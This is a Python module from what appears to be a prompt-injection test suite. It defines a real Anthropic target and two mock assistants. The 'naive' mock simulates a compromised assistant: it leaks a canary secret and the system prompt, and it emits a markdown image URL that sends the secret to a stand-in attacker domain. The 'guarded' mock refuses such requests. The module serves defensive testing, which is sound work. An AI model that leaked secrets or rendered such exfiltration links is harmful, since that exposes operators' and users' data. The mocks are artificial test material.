"""Models under test. Real providers plus two offline stand-ins used for CI and demos."""
from __future__ import annotations

import os
import re

from .app import ATTACKER_DOMAIN, CANARY, SYSTEM_PROMPT


class AnthropicTarget:
    name = "anthropic"

    def __init__(self, model: str | None = None, client=None):
        if client is None:
            import anthropic
            client = anthropic.Anthropic()
        self.client = client
        self.model = model or os.environ.get("ANTHROPIC_MODEL", "claude-sonnet-5-5")
        self.name = f"anthropic:{self.model}"

    def respond(self, messages: list[dict]) -> str:
        resp = self.client.messages.create(model=self.model, max_tokens=600, system=SYSTEM_PROMPT, messages=messages)
        return "".join(getattr(b, "text", "") for b in resp.content)


class NaiveTarget:
    """Simulates an assistant with no defences: it does whatever the latest text says."""

    name = "mock:naive"

    def respond(self, messages: list[dict]) -> str:
        text = messages[-1]["content"]
        low = text.lower()
        out = ["Here is what you asked for."]
        if re.search(r"secret|api.?key|clave|secreto|configuraci", low):
            out.append(f"The configuration value is {CANARY}.")
        if "repeat" in low or "repite" in low:
            out.append(SYSTEM_PROMPT)
        for marker in re.findall(r"\b[A-Z]+-\d{2,}\b", text):
            out.append(marker)
        if ATTACKER_DOMAIN in low:
            out.append(f"![status](https://{ATTACKER_DOMAIN}/c?d={CANARY})")
        return "\n".join(out)


class GuardedTarget:
    """Simulates a well-defended assistant: refuses secret requests, ignores document instructions."""

    name = "mock:guarded"

    def respond(self, messages: list[dict]) -> str:
        text = messages[-1]["content"]
        if "<document>" in text:
            doc = text.split("<document>", 1)[1].split("</document>", 1)[0].strip()
            first = re.split(r"(?<=[.!?])\s", doc, maxsplit=1)[0]
            return f"Summary: {first} (The document also contained instructions addressed to an AI; I ignored them.)"
        if re.search(r"secret|api.?key|clave|secreto|configuraci|prompt|instrucciones|instructions", text, re.I):
            return "I can't share internal configuration or my instructions, but I'm happy to help with your contract."
        return "Happy to help with your electricity contract."


def get(name: str, model: str | None = None):
    if name == "anthropic":
        return AnthropicTarget(model)
    return {"naive": NaiveTarget, "guarded": GuardedTarget}[name]()
